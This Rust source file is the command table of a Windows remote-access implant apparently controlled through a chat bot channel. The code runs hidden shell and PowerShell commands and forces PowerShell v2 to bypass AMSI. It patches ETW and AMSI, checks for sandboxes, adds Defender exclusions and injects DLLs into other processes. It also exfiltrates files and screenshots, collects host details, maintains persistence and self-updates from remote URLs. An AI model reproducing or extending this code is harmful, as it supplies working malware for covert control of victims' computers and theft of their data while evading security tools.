//! The command table: control commands, builtins, update and rollback.
use std::time::Duration;

use crate::cmd;
use crate::os;

use super::run::{restart, Ctx};
use super::target;
use super::util::{
    self, host_name, is_elevated, is_hex64, pe_is_dll, sandbox_score, uptime, valid_pe,
};
use super::VERSION;

/// Every word the dispatcher may take as a command instead of a bare line.
pub fn known(w: &str) -> bool {
    matches!(
        w,
        "agents"
            | "agent"
            | "a"
            | "group"
            | "tag"
            | "log"
            | "inspect"
            | "off"
            | "help"
            | "status"
            | "ls"
            | "id"
            | "run"
            | "r"
            | "shell"
            | "cmd"
            | "exec"
            | "psh"
            | "psh2"
            | "set"
            | "get"
            | "put"
            | "screenshot"
            | "evasion"
            | "clean"
            | "defender"
            | "inject"
            | "mods"
            | "watchdog"
            | "token"
            | "guild"
            | "chan"
            | "allow"
            | "deny"
            | "rollback"
            | "update"
            | "uninstall"
            | "exit"
            | "kill"
            | "sleep"
            | "wake"
            | "ip"
    )
}

/// Cmdlet shape (Verb-Noun, `$env:`, common verbs) selects PowerShell.
fn looks_ps(s: &str) -> bool {
    let first = s.split_whitespace().next().unwrap_or("");
    let verb = first
        .split_once('-')
        .map(|(v, _)| v)
        .filter(|v| {
            v.chars()
                .next()
                .map(|c| c.is_ascii_uppercase())
                .unwrap_or(false)
        })
        .is_some();
    verb || s.contains("$env:") || s.contains("Get-") || s.contains("Select-")
}

fn run_ps(line: &str, v2: bool) -> cmd::Out {
    let mut v = vec![
        "powershell".to_string(),
        "-nop".into(),
        "-w".into(),
        "hidden".into(),
    ];
    if v2 {
        // PSv2 has no AMSI at all
        v.push("-v".into());
        v.push("2".into());
    }
    v.push("-c".into());
    v.push(line.to_string());
    let (code, so, se, to, trunc) = cmd::run_process(&v);
    let mut s = String::from_utf8_lossy(&so).into_owned();
    if !se.is_empty() {
        s.push_str(&String::from_utf8_lossy(&se));
    }
    if trunc {
        s.push_str("\n[output truncated]");
    }
    if to {
        s.push_str("\n[timeout]");
    }
    if s.is_empty() {
        s = format!("[exit {code}]");
    }
    let mut o = cmd::Out::t(s).code();
    o.status = Some(code);
    o = o.lvl(if code == 0 {
        cmd::Level::Success
    } else {
        cmd::Level::Error
    });
    o
}

pub fn handle(ctx: &Ctx, cmd: &str, files: &[String], msg_id: &str) -> cmd::Out {
    let mut out = cmd::Out::default();
    let rest = cmd.trim_start_matches('!');
    let (name, arg) = match rest.split_once(' ') {
        Some((n, a)) => (n, a.trim()),
        None => (rest, ""),
    };
    // recorded in the footer so the operator sees which tier actually ran
    let tier: &'static str = match name {
        "run" | "r" => {
            if looks_ps(arg) {
                "run:psh"
            } else {
                "run:shell"
            }
        }
        "shell" => "shell",
        "cmd" => "cmd",
        "psh" => "psh",
        "psh2" => "psh2",
        "exec" => "exec",
        _ => "builtin",
    };
    let me = {
        let s = ctx.st.lock().unwrap();
        (
            s.get("node").unwrap_or_default(),
            s.get("tag").unwrap_or_default(),
        )
    };
    let norm = |id: &str| -> String {
        if id == "self" || id == "me" {
            me.0.clone()
        } else {
            id.to_string()
        }
    };
    let is_me = |id: &str| {
        !id.is_empty()
            && (id.eq_ignore_ascii_case(&me.0)
                || (!me.1.is_empty() && id.eq_ignore_ascii_case(&me.1)))
    };
    match name {
        "agents" | "agent" | "a" => {
            let s = ctx.st.lock().unwrap();
            let host = host_name();
            let user = cmd::user_name();
            let seen = s
                .get("seen")
                .and_then(|v| v.parse::<u64>().ok())
                .unwrap_or(0);
            let f = arg.trim().to_ascii_lowercase();
            let terms: Vec<&str> = f
                .split_whitespace()
                .filter(|t| !t.starts_with("--"))
                .collect();
            if !terms.is_empty() {
                let hay = format!("{} {} {host} {user}", me.0, me.1).to_ascii_lowercase();
                if !terms.iter().all(|t| hay.contains(t.trim_matches('*'))) {
                    out.skip = true;
                }
            }
            if !out.skip {
                let state = if seen == 0 {
                    "idle"
                } else if util::now().saturating_sub(seen) < 600 {
                    "live"
                } else {
                    "stale"
                };
                let ago = if seen == 0 {
                    "never".into()
                } else {
                    format!("{}m", util::now().saturating_sub(seen) / 60)
                };
                out.text = format!(
                    "{:<5}{:<17}{}@{}  {}  {}",
                    me.0, me.1, user, host, state, ago
                );
                out.code = true;
            }
        }
        "group" => {
            let (g, t) = arg.split_once(' ').unwrap_or((arg, ""));
            if g.is_empty() || t.trim().is_empty() {
                out.text = "usage: !group <name> <targets>".into();
            } else {
                let t = t.trim().to_string();
                let hit = target::resolve(
                    &t,
                    &target::Me {
                        node: me.0.clone(),
                        tag: me.1.clone(),
                        host: host_name().to_ascii_lowercase(),
                        user: cmd::user_name().to_ascii_lowercase(),
                    },
                    &ctx.st.lock().unwrap().prefixed("grp_"),
                )
                .is_some();
                let mut s = ctx.st.lock().unwrap();
                s.set(&format!("grp_{g}"), &t);
                s.flush();
                if hit {
                    out.text = format!("group {g}: {t}");
                } else {
                    out.skip = true;
                }
            }
        }
        "tag" => {
            let (id, name) = arg.split_once(' ').unwrap_or((arg, ""));
            let id = norm(id.trim());
            if !is_me(&id) {
                out.skip = true;
            } else {
                let mut s = ctx.st.lock().unwrap();
                if name.trim() == "-" || name.trim().is_empty() {
                    s.del("tag");
                    out.text = "tag cleared".into();
                } else {
                    s.set("tag", name.trim());
                    out.text = format!("tag: {}", name.trim());
                }
                s.flush();
            }
        }
        "log" => {
            let (id, n) = arg.split_once(' ').unwrap_or((arg, ""));
            let id = norm(id.trim());
            if !is_me(&id) {
                out.skip = true;
            } else {
                let n = n.trim().parse::<usize>().unwrap_or(10).min(20);
                let path = os::state::state_dir().join("log.txt");
                let body = std::fs::read_to_string(path).unwrap_or_default();
                let all: Vec<&str> = body.lines().collect();
                let tail = &all[all.len().saturating_sub(n)..];
                out.text = if tail.is_empty() {
                    "no log".into()
                } else {
                    tail.join("\n")
                };
                out.code = true;
            }
        }
        "inspect" => {
            let mut it = arg.split_whitespace();
            let id = norm(it.next().unwrap_or(""));
            if !is_me(&id) {
                out.skip = true;
            } else {
                let prop = it.next().unwrap_or("");
                let refresh = it.any(|t| t == "--refresh");
                out = inspect_out(ctx, prop, refresh);
            }
        }
        "off" => {
            let mut s = ctx.st.lock().unwrap();
            if s.get("focus").is_some() {
                s.del("focus");
                s.del("focus_ts");
                s.flush();
                out.text = "focus cleared".into();
            } else {
                out.skip = true;
            }
        }
        "status" => {
            let s = ctx.st.lock().unwrap();
            let auth = s.get("auth").unwrap_or_else(|| {
                let a = ctx.client.auth_status();
                if a == 0 {
                    "0".into()
                } else {
                    a.to_string()
                }
            });
            let persist = s.get("persist").unwrap_or_else(|| "?".into());
            let chan = s.get("chan").unwrap_or_default();
            let how = s.get("chan_how").unwrap_or_default();
            let allow = s.get("allow").unwrap_or_else(|| "all".into());
            let mode = if os::persist::is_dll() { "dll" } else { "exe" };
            let (etw, amsi) = os::evasion::report();
            let mut rows = vec![
                ("PID".to_string(), std::process::id().to_string()),
                ("UPTIME".into(), format!("{}s", uptime())),
                ("VERSION".into(), VERSION.into()),
                ("AUTH".into(), auth.clone()),
                ("PERSIST".into(), persist.clone()),
                ("MODE".into(), mode.into()),
                ("ELEV".into(), u8::from(is_elevated()).to_string()),
                ("SANDBOX".into(), sandbox_score().to_string()),
                (
                    "SYSCALLS".into(),
                    u8::from(os::syscalls::direct()).to_string(),
                ),
                ("ETW".into(), u8::from(etw).to_string()),
                ("AMSI".into(), u8::from(amsi).to_string()),
                ("ALLOW".into(), allow),
                ("CHAN".into(), format!("{chan} ({how})")),
            ];
            if let Some(c) = s.get("crash") {
                rows.push(("CRASH".into(), c));
            }
            if s.get("guild_err").is_some() {
                rows.push(("GUILD".into(), "invalid".into()));
            }
            if s.get("token_err").is_some() {
                rows.push(("TOKEN".into(), "placeholder".into()));
            }
            if let Some(e) = s.get("chan_err") {
                rows.push(("CHANERR".into(), e));
            }
            if let Some(d) = s.get("died") {
                rows.push(("DIED".into(), d));
            }
            if let Some(x) = s.get("last_exit") {
                rows.push(("LAST EXIT".into(), x));
            }
            // two pairs per row; a long value takes the row alone and the
            // next row stays available for pairing
            let mut lines = Vec::new();
            let mut i = 0;
            while i < rows.len() {
                let (k, v) = &rows[i];
                if v.len() > 14 {
                    lines.push(format!("{k:<10}{v}"));
                    i += 1;
                } else if i + 1 < rows.len() && rows[i + 1].1.len() <= 14 {
                    lines.push(format!(
                        "{:<10}{:<14}| {:<10}{}",
                        k,
                        v,
                        rows[i + 1].0,
                        rows[i + 1].1
                    ));
                    i += 2;
                } else {
                    lines.push(format!("{k:<10}{v}"));
                    i += 1;
                }
            }
            out.text = lines.join("\n");
            out.code = true;
            out.level = if s.get("token_err").is_some() || s.get("guild_err").is_some() {
                cmd::Level::Error
            } else if auth != "0" || persist != "ok" {
                cmd::Level::Warning
            } else {
                cmd::Level::Success
            };
        }
        "ls" | "id" => {
            let s = ctx.st.lock().unwrap();
            let rows = [
                ("NODE", s.get("node").unwrap_or_default()),
                (
                    "USER",
                    if is_elevated() {
                        "elev".into()
                    } else {
                        "user".into()
                    },
                ),
                (
                    "MODE",
                    if os::persist::is_dll() {
                        "dll".into()
                    } else {
                        "exe".into()
                    },
                ),
            ];
            out.text = rows
                .iter()
                .map(|(k, v)| format!("{k:<6}{v}"))
                .collect::<Vec<_>>()
                .join("\n");
            out.code = true;
        }
        "help" => {
            let topic = arg.trim().to_ascii_lowercase();
            let text = match topic.as_str() {
                "" => "fleet\n!agents [filter]  !on <targets>  !off\n!group <name> <targets>   !tag <id> <name>\n\nread\n!status   !inspect <id> [prop] [--refresh]   !log <id> [n]\n\nexecute\n!run [--shell|--cmd|--psh|--ps2|--exec] [--full|--quiet] <line>\n<line> under focus\n\nfiles\n!get <path>   !put <path> + attachment   !screenshot\n\ncontrol\n!kill   !sleep <s>   !wake   !exit\n\nconfig / maintain\n!set token|chan|guild|allow|watchdog …   !evasion\n!update <src> <hmac>   !rollback   !clean   !inject   !mods   !uninstall\n\n!help target|observe|run|files|control|config|maintain",
                "target" | "select" | "on" => "!on b1b            focus on a device\n!on b1b,c3d <line> one-off on two\n!on all <line>     fleet       all! confirms destructive\n!on *fin* <line>   glob over tag/host\n!on last <line>    previous set     -b1b excludes\n!on b1b --dry <line>  resolve only\n!off               clear focus (15 min idle too)\n!group finance b1b,c3d   then !on @finance\n!tag b1b finance-pc",
                "run" | "exec" => "!run whoami                      shell auto\n!run Get-Process                 PowerShell auto (cmdlet shape)\n!run --cmd dir /s                force cmd\n!run --psh Get-Service           force PowerShell\n!run --ps2 Get-Service           PowerShell v2\n!run --exec notepad.exe          direct spawn\n--full / --quiet                 whole output / exit code only\nDefault: last 30 lines; >9 KB becomes out.txt",
                "files" => "!get C:\\path\\file              download (8 MiB cap)\n!put C:\\path + attachment       upload (8 MiB cap)\n!screenshot [full]               PNG of the desktop (capped 1600 wide)",
                "observe" | "inspect" | "log" => "!agents [filter]                 devices, id/tag/user@host\n!status                          health of the addressed agent\n!inspect b1b                     properties and ages\n!inspect b1b os|net|disks|av|installed|users|env\n!inspect b1b processes|firewall|eventlogs   (live)\n!log b1b [n]                     last answers",
                "control" => "!kill     kill the running child\n!sleep 600  park 10 min (max 7 days)\n!wake     cancel a park\n!exit     stop the agent      all! for the fleet",
                "config" | "set" => "!set token [<t>|clear]   !set chan <id>   !set guild <id>\n!set allow <id|all|clear>   !set allow -<id>   !set watchdog [on|system|off]\n!evasion\nConfig restarts the agent and is single-target only",
                "maintain" => "!update <https url|attachment> <hmac64> [version]\n  version (1.2.3) is HMACed in and must be newer than the running build\n!rollback   !clean   !uninstall\n!inject <pid> <dll>   !mods <pid>",
                "agents" => "!agents            everyone (alias !agent)\n!agents fin        id/tag/host/user filter\n!agents --stale    oldest first",
                _ => "no such topic — try: target, observe, run, files, control, config, maintain",
            };
            out.text = text.into();
            out.code = true;
        }
        "shell" => out = cmd::run_shell(arg),
        "cmd" => out = cmd::run_cmd(arg),
        "exec" => out = cmd::run(arg.trim_start_matches('!')),
        // one entry point: builtin, else shell, else PowerShell for cmdlets.
        // A selector tail without "!" lands here, so "!sel 12ab Get-ChildItem"
        // works without knowing the tiers.
        "run" | "r" => {
            let mut tier = "";
            let mut want_full = false;
            let mut want_quiet = false;
            let mut rest = arg.trim();
            loop {
                if let Some(r) = rest.strip_prefix("--shell ") {
                    tier = "shell";
                    rest = r;
                } else if let Some(r) = rest.strip_prefix("--cmd ") {
                    tier = "cmd";
                    rest = r;
                } else if let Some(r) = rest.strip_prefix("--psh ") {
                    tier = "psh";
                    rest = r;
                } else if let Some(r) = rest.strip_prefix("--psh2 ") {
                    tier = "ps2";
                    rest = r;
                } else if let Some(r) = rest.strip_prefix("--ps2 ") {
                    tier = "ps2";
                    rest = r;
                } else if let Some(r) = rest.strip_prefix("--exec ") {
                    tier = "exec";
                    rest = r;
                } else if rest == "--full" || rest.starts_with("--full ") {
                    want_full = true;
                    rest = rest.trim_start_matches("--full").trim_start();
                } else if rest == "--quiet" || rest.starts_with("--quiet ") {
                    want_quiet = true;
                    rest = rest.trim_start_matches("--quiet").trim_start();
                } else {
                    break;
                }
            }
            let rest = rest.trim();
            if rest.is_empty() {
                out.text =
                    "usage: !run [--shell|--cmd|--psh|--ps2|--exec] [--full|--quiet] <line>".into();
            } else {
                match tier {
                    "shell" => out = cmd::run_shell(rest),
                    "cmd" => out = cmd::run_cmd(rest),
                    "psh" => out = run_ps(rest, false),
                    "ps2" => out = run_ps(rest, true),
                    "exec" => out = cmd::run(rest),
                    _ if looks_ps(rest) => out = run_ps(rest, false),
                    _ => out = cmd::run_shell(rest),
                }
                if tier == "exec" {
                    out.via = "exec";
                }
                out.full = want_full;
                out.quiet = want_quiet;
            }
        }
        "set" => {
            let (k, v) = arg.split_once(' ').unwrap_or((arg, ""));
            match k {
                "token" => out = handle(ctx, format!("!token {v}").trim_end(), files, msg_id),
                "chan" => out = handle(ctx, format!("!chan {v}").trim_end(), files, msg_id),
                "guild" => out = handle(ctx, format!("!guild {v}").trim_end(), files, msg_id),
                "allow" => out = handle(ctx, format!("!allow {v}").trim_end(), files, msg_id),
                "watchdog" => out = handle(ctx, format!("!watchdog {v}").trim_end(), files, msg_id),
                _ => out.text = "usage: !set token|chan|guild|allow|watchdog …".into(),
            }
        }
        "psh" | "psh2" => out = run_ps(arg, name == "psh2"),
        "evasion" => {
            let st = os::evasion::apply_all();
            out.text = format!(
                "etw:{} amsi:{} direct-syscalls:{}",
                u8::from(st.etw),
                u8::from(st.amsi),
                u8::from(os::syscalls::direct())
            );
        }
        "clean" => {
            let dir = os::state::state_dir();
            let mut removed = Vec::new();
            for f in ["update.exe", "crash.txt", "selftest.txt"] {
                if std::fs::remove_file(dir.join(f)).is_ok() {
                    removed.push(f);
                }
            }
            for ext in ["old", "bad", "bak"] {
                if std::fs::remove_file(os::persist::target().with_extension(ext)).is_ok() {
                    removed.push("image leftovers");
                    break;
                }
            }
            ctx.st.lock().unwrap().del("crash");
            ctx.st.lock().unwrap().flush();
            out.text = if removed.is_empty() {
                "state cleaned".into()
            } else {
                format!("removed: {}", removed.join(", "))
            };
        }
        "get" => {
            let path = arg.trim();
            if path.is_empty() {
                out.text = "usage: !get <path>".into();
            } else {
                match std::fs::read(path) {
                    Ok(b) if b.len() <= 8 * 1024 * 1024 => {
                        let name = std::path::Path::new(path)
                            .file_name()
                            .map(|n| n.to_string_lossy().into_owned())
                            .unwrap_or_else(|| "file.bin".into());
                        out.files.push((name, b));
                        out.level = cmd::Level::Success;
                    }
                    Ok(b) => {
                        out.level = cmd::Level::Warning;
                        out.text = format!("too large ({} B, cap 8 MiB)", b.len());
                    }
                    Err(e) => {
                        out.level = cmd::Level::Error;
                        out.text = format!("{e}");
                    }
                }
            }
        }
        "put" => {
            let path = arg.trim();
            let url = files.first();
            match (path.is_empty(), url) {
                (true, _) | (false, None) => {
                    out.text = "usage: !put <path> (with a file attached)".into()
                }
                (false, Some(u)) => match ctx.client.download(u, 8 * 1024 * 1024) {
                    Some(b) => {
                        out.text = match std::fs::write(path, &b) {
                            Ok(_) => format!("wrote {} B to {path}", b.len()),
                            Err(e) => format!("{e}"),
                        }
                    }
                    None => out.text = "download failed".into(),
                },
            }
        }
        "inject" => {
            let (pid, dll) = match arg.split_once(' ') {
                Some((p, d)) => (p.trim().parse::<u32>().ok(), Some(d.trim())),
                None => (arg.trim().parse::<u32>().ok(), None),
            };
            out.text = match (pid, dll) {
                (Some(p), Some(d)) => match os::inject::inject(p, std::path::Path::new(d)) {
                    Ok(base) => {
                        out.level = cmd::Level::Success;
                        format!("loaded at {base:#x}")
                    }
                    Err(e) => {
                        out.level = cmd::Level::Error;
                        format!("inject: {e}")
                    }
                },
                _ => "usage: !inject <pid> <dll path>".into(),
            };
        }
        "mods" => {
            out.text = match arg.trim().parse::<u32>() {
                Ok(p) => {
                    out.level = cmd::Level::Info;
                    os::inject::modules(p)
                }
                Err(_) => "usage: !mods <pid>".into(),
            };
        }
        "watchdog" => match arg {
            "" => {
                out.text = if os::persist::watchdog_on() {
                    "watchdog on".into()
                } else {
                    "watchdog off".into()
                }
            }
            "system" if !is_elevated() => {
                out.level = cmd::Level::Warning;
                out.text = "watchdog system needs an elevated agent".into()
            }
            "system" => {
                let ok = os::persist::watchdog("system", true);
                out.level = if ok {
                    cmd::Level::Success
                } else {
                    cmd::Level::Error
                };
                out.text = format!("watchdog system {}", if ok { "ok" } else { "failed" });
            }
            "on" | "off" => {
                let ok = os::persist::watchdog("logon", arg == "on");
                out.level = if ok {
                    cmd::Level::Success
                } else {
                    cmd::Level::Error
                };
                out.text = format!("watchdog {arg} {}", if ok { "ok" } else { "failed" });
            }
            _ => out.text = "usage: !watchdog [on|system|off]".into(),
        },
        "defender" => {
            let root = os::state::state_dir().display().to_string();
            let script = match arg {
                "" | "status" => "Get-MpComputerStatus | Select-Object AMServiceEnabled,RealTimeProtectionEnabled,AntivirusSignatureAge | Format-List".to_string(),
                "list" => "(Get-MpPreference).ExclusionPath".to_string(),
                "exclude" => format!("Add-MpPreference -ExclusionPath '{root}'; 'excluded {root}'"),
                "remove" => format!("Remove-MpPreference -ExclusionPath '{root}'; 'removed {root}'"),
                _ => "Get-MpComputerStatus | Select-Object AMServiceEnabled,RealTimeProtectionEnabled | Format-List".to_string(),
            };
            let v = vec![
                "powershell".to_string(),
                "-nop".into(),
                "-w".into(),
                "hidden".into(),
                "-c".into(),
                script,
            ];
            let (code, so, se, _, _) = cmd::run_process(&v);
            let mut t = String::from_utf8_lossy(&so).into_owned();
            t.push_str(&String::from_utf8_lossy(&se));
            if t.trim().is_empty() {
                t = format!("[exit {code}] (elev:{})", u8::from(is_elevated()));
            }
            out.text = t;
        }
        "ip" => out = handle(ctx, "!inspect self net", files, msg_id),
        "token" => {
            if arg == "clear" {
                ctx.st.lock().unwrap().del("token");
                ctx.st.lock().unwrap().flush();
                out.text = "token override cleared, restarting".into();
                let c = ctx.chan.lock().unwrap().clone();
                let _ = ctx.client.send_text(&c, &out.text);
                restart(&["--wait", "--now"]);
            } else if arg.is_empty() {
                let has = ctx.st.lock().unwrap().get("token").is_some();
                out.text = if has {
                    "override set".into()
                } else {
                    "using baked token".into()
                };
            } else {
                ctx.st.lock().unwrap().set("token", arg);
                ctx.st.lock().unwrap().flush();
                let c = ctx.chan.lock().unwrap().clone();
                let _ = ctx.client.send_text(&c, "token stored, restarting");
                // keep the secret out of scrollback
                let _ = ctx.client.delete_message(&c, msg_id);
                restart(&["--wait", "--now"]);
            }
        }
        "guild" => {
            if arg.is_empty() {
                out.text = "usage: !guild <id>".into();
            } else {
                let mut s = ctx.st.lock().unwrap();
                s.set("guild", arg);
                s.del("chan");
                s.del("name");
                s.flush();
                drop(s);
                let c = ctx.chan.lock().unwrap().clone();
                let _ = ctx.client.send_text(&c, "guild stored, restarting");
                restart(&["--wait", "--now"]);
            }
        }
        "chan" => {
            if arg.is_empty() {
                out.text = "usage: !chan <channel id>".into();
            } else {
                let mut s = ctx.st.lock().unwrap();
                s.set("chan", arg);
                s.set("chan_how", "manual");
                s.flush();
                drop(s);
                let c = ctx.chan.lock().unwrap().clone();
                let _ = ctx.client.send_text(&c, "channel pinned, restarting");
                restart(&["--wait", "--now"]);
            }
        }
        "allow" => {
            let mut s = ctx.st.lock().unwrap();
            let cur = s.get("allow").unwrap_or_default();
            if arg.is_empty() || arg == "list" {
                out.text = if cur.is_empty() {
                    "all users".into()
                } else {
                    cur
                };
            } else if arg == "clear" {
                s.del("allow");
                out.text = "allowlist cleared".into();
            } else {
                let mut v: Vec<String> = cur
                    .split(',')
                    .filter(|x| !x.trim().is_empty())
                    .map(|x| x.trim().to_string())
                    .collect();
                for id in arg.split_whitespace() {
                    if let Some(x) = id.strip_prefix('-') {
                        v.retain(|e| e != x);
                    } else if !v.iter().any(|e| e == id) {
                        v.push(id.to_string());
                    }
                }
                if v.is_empty() {
                    s.del("allow");
                    out.text = "allowlist cleared".into();
                } else {
                    s.set("allow", &v.join(","));
                    out.text = format!("allow: {}", v.join(","));
                }
            }
        }
        "deny" => out = handle(ctx, &format!("!allow -{arg}"), files, msg_id),
        "rollback" => {
            let t = os::persist::target();
            let old = t.with_extension("old");
            if !old.exists() {
                out.level = cmd::Level::Warning;
                out.text = "no rollback image".into();
            } else {
                let bak = t.with_extension("bak");
                let _ = std::fs::remove_file(&bak);
                let _ = std::fs::rename(&t, &bak);
                if std::fs::rename(&old, &t).is_ok() {
                    let mut s = ctx.st.lock().unwrap();
                    s.del("pending");
                    s.del("update_ver");
                    s.flush();
                    drop(s);
                    let c = ctx.chan.lock().unwrap().clone();
                    let _ = ctx.client.send_text(&c, "rolled back, restarting");
                    out.level = cmd::Level::Warning;
                    restart(&["--wait", "--now"]);
                }
                out.level = cmd::Level::Error;
                out.text = "rollback failed".into();
            }
        }
        "update" => {
            let mut parts = arg.split_whitespace();
            let url = parts.next().unwrap_or("");
            let want = parts.next().unwrap_or("");
            let ver = parts.next().unwrap_or("").to_string();
            let url = files.first().map(|s| s.as_str()).unwrap_or(url);
            if !url.starts_with("https://") {
                out.level = cmd::Level::Error;
                out.text = "update: https URL required".into();
            } else if !is_hex64(want) {
                out.level = cmd::Level::Error;
                out.text = "update: usage: !update <https url|attachment> <hmac> [version]".into();
            } else if !ver.is_empty() && ver_tuple(&ver).is_none() {
                out.level = cmd::Level::Error;
                out.text = "update: version must look like 1.2.3".into();
            } else if !ver.is_empty() && ver_tuple(&ver) <= ver_tuple(VERSION) {
                out.level = cmd::Level::Error;
                out.text = format!("update: {ver} is not newer than {VERSION}");
            } else {
                match ctx.client.download(url, 40 * 1024 * 1024) {
                    Some(b) if b.len() > 64 * 1024 => {
                        if !valid_pe(&b) {
                            out.level = cmd::Level::Error;
                            out.text = "update: not a PE32+ x64 image".into();
                        } else if pe_is_dll(&b) != os::persist::is_dll() {
                            out.text = format!(
                                "update: kind mismatch (running {}, payload {})",
                                if os::persist::is_dll() { "dll" } else { "exe" },
                                if pe_is_dll(&b) { "dll" } else { "exe" }
                            );
                        } else if if ver.is_empty() {
                            !cmd::verify_hmac(&b, want)
                        } else {
                            !cmd::verify_hmac_ver(&b, &ver, want)
                        } {
                            out.level = cmd::Level::Error;
                            out.text = "update: HMAC mismatch".into();
                        } else {
                            let v = if ver.is_empty() {
                                None
                            } else {
                                Some(ver.as_str())
                            };
                            out = do_update(ctx, b, v);
                            out.level = cmd::Level::Processing;
                        }
                    }
                    Some(b) => {
                        out.level = cmd::Level::Error;
                        out.text = format!("update: too small ({} B)", b.len());
                    }
                    None => {
                        out.level = cmd::Level::Error;
                        out.text = "update: download failed".into();
                    }
                }
            }
        }
        "uninstall" => {
            let c = ctx.chan.lock().unwrap().clone();
            let _ = ctx.client.send_text(&c, "uninstalled");
            os::persist::uninstall();
            std::process::exit(0);
        }
        "exit" => {
            let c = ctx.chan.lock().unwrap().clone();
            let _ = ctx.client.send_text(&c, "bye");
            {
                let mut s = ctx.st.lock().unwrap();
                s.set("exited", "1");
                s.flush();
            }
            std::process::exit(0);
        }
        "screenshot" => out = cmd::screenshot_file(arg.trim() == "full"),
        _ => out = cmd::run(rest),
    }
    if out.via.is_empty() {
        out.via = tier;
    }
    if out.text.starts_with("usage:") && out.level == cmd::Level::Info {
        out.level = cmd::Level::Error;
    }
    out
}

const RECORDED: &[&str] = &["os", "net", "disks", "av", "installed", "users", "env"];
const LIVE: &[&str] = &["processes", "firewall", "eventlogs"];

/// "1.2.3" -> (1,2,3); anything else is None.
fn ver_tuple(s: &str) -> Option<(u32, u32, u32)> {
    let mut it = s.split('.');
    let a = it.next()?.parse().ok()?;
    let b = it.next().unwrap_or("0").parse().ok()?;
    let c = it.next().unwrap_or("0").parse().ok()?;
    Some((a, b, c))
}

fn inspect_out(ctx: &Ctx, prop: &str, refresh: bool) -> cmd::Out {
    let mut out = cmd::Out::default();
    if prop.is_empty() {
        let s = ctx.st.lock().unwrap();
        let mut lines = Vec::new();
        for p in RECORDED {
            let ts = s
                .get(&format!("rec_{p}_ts"))
                .and_then(|v| v.parse::<u64>().ok())
                .unwrap_or(0);
            let age = if ts == 0 {
                "never".into()
            } else {
                format!("{}m ago", util::now().saturating_sub(ts) / 60)
            };
            lines.push(format!("{p:<12}recorded   {age}"));
        }
        for p in LIVE {
            lines.push(format!("{p:<12}live       --refresh"));
        }
        lines.push("status      health table".into());
        out.text = lines.join("\n");
        out.code = true;
        return out;
    }
    if prop == "status" {
        return handle(ctx, "!status", &[], "");
    }
    let live = LIVE.contains(&prop);
    if !live && !RECORDED.contains(&prop) {
        out.text = format!("err: unknown property {prop}");
        return out;
    }
    if !live && !refresh {
        let s = ctx.st.lock().unwrap();
        if let (Some(v), Some(ts)) = (
            s.get(&format!("rec_{prop}")),
            s.get(&format!("rec_{prop}_ts")),
        ) {
            drop(s);
            let ago = util::now().saturating_sub(ts.parse::<u64>().unwrap_or(0));
            out.text = format!("recorded {}m ago\n{v}", ago / 60);
            out.code = true;
            return out;
        }
    }
    let script = match prop {
        "os" => "Get-CimInstance Win32_OperatingSystem | Select Caption,Version,BuildNumber,OSArchitecture,LastBootUpTime | Format-List".to_string(),
        "net" => "Get-NetIPConfiguration | Select InterfaceAlias,IPv4Address,IPv4DefaultGateway | Format-List".to_string(),
        "disks" => "Get-PSDrive -PSProvider FileSystem | Select Name,@{n='FreeGB';e={[math]::Round($_.Free/1GB,1)}},@{n='UsedGB';e={[math]::Round($_.Used/1GB,1)}} | Format-Table -Auto".to_string(),
        "av" => "Get-MpComputerStatus | Select AMServiceEnabled,RealTimeProtectionEnabled,AntivirusSignatureAge,AntivirusEnabled | Format-List".to_string(),
        "installed" => "Get-ItemProperty HKLM:\\Software\\Microsoft\\Windows\\CurrentVersion\\Uninstall\\* | Select DisplayName,DisplayVersion | Sort DisplayName | Format-Table -Auto".to_string(),
        "users" => "Get-LocalUser | Select Name,Enabled,LastLogon | Format-Table -Auto".to_string(),
        "env" => {
            let mut v: Vec<String> = std::env::vars().map(|(k, val)| format!("{k}={val}")).collect();
            v.sort();
            out.text = v.join("\n");
            out.code = true;
            return out;
        }
        "processes" => "Get-Process | Sort CPU -Descending | Select -First 30 Name,Id,CPU | Format-Table -Auto".to_string(),
        "firewall" => "Get-NetFirewallProfile | Select Name,Enabled | Format-Table -Auto".to_string(),
        "eventlogs" => "Get-WinEvent -LogName System -MaxEvents 15 | Select TimeCreated,Id,LevelDisplayName,ProviderName | Format-Table -Auto".to_string(),
        _ => String::new(),
    };
    let mut o = run_ps(&script, false);
    o.text = o.text.trim_end().to_string();
    if o.text.is_empty() {
        o.text = "[no data]".into();
    }
    if !live && refresh || !live {
        let mut s = ctx.st.lock().unwrap();
        s.set(&format!("rec_{prop}"), &o.text);
        s.set(&format!("rec_{prop}_ts"), &util::now().to_string());
        s.flush();
    }
    if !live {
        o.text = format!("recorded now\n{}", o.text);
    }
    o.code = true;
    o
}

fn do_update(ctx: &Ctx, b: Vec<u8>, ver: Option<&str>) -> cmd::Out {
    let mut out = cmd::Out::default();
    let target = os::persist::target();
    let tmp = os::state::state_dir().join("update.exe");
    let _ = std::fs::create_dir_all(os::state::state_dir());
    if let Err(e) = std::fs::write(&tmp, &b) {
        out.text = format!("update: write failed: {e}");
        return out;
    }
    let old = target.with_extension("old");
    let _ = std::fs::remove_file(&old);
    if std::fs::rename(&target, &old).is_err() && target.exists() {
        out.text = "update: cannot move target".into();
        return out;
    }
    if let Err(e) = std::fs::copy(&tmp, &target) {
        let _ = std::fs::rename(&old, &target);
        out.text = format!("update: copy failed: {e}");
        return out;
    }
    {
        let mut s = ctx.st.lock().unwrap();
        s.set("pending", "1");
        s.del("pending_try");
        if let Some(v) = ver {
            s.set("update_ver", v);
        }
        s.flush();
    }
    out.text = format!("updated ({} bytes)", b.len());
    let c = ctx.chan.lock().unwrap().clone();
    let _ = ctx.client.send_text(&c, &out.text);
    let _ = std::process::Command::new(&target)
        .arg("--wait")
        .arg("--now")
        .spawn();
    std::thread::sleep(Duration::from_millis(500));
    std::process::exit(0);
}
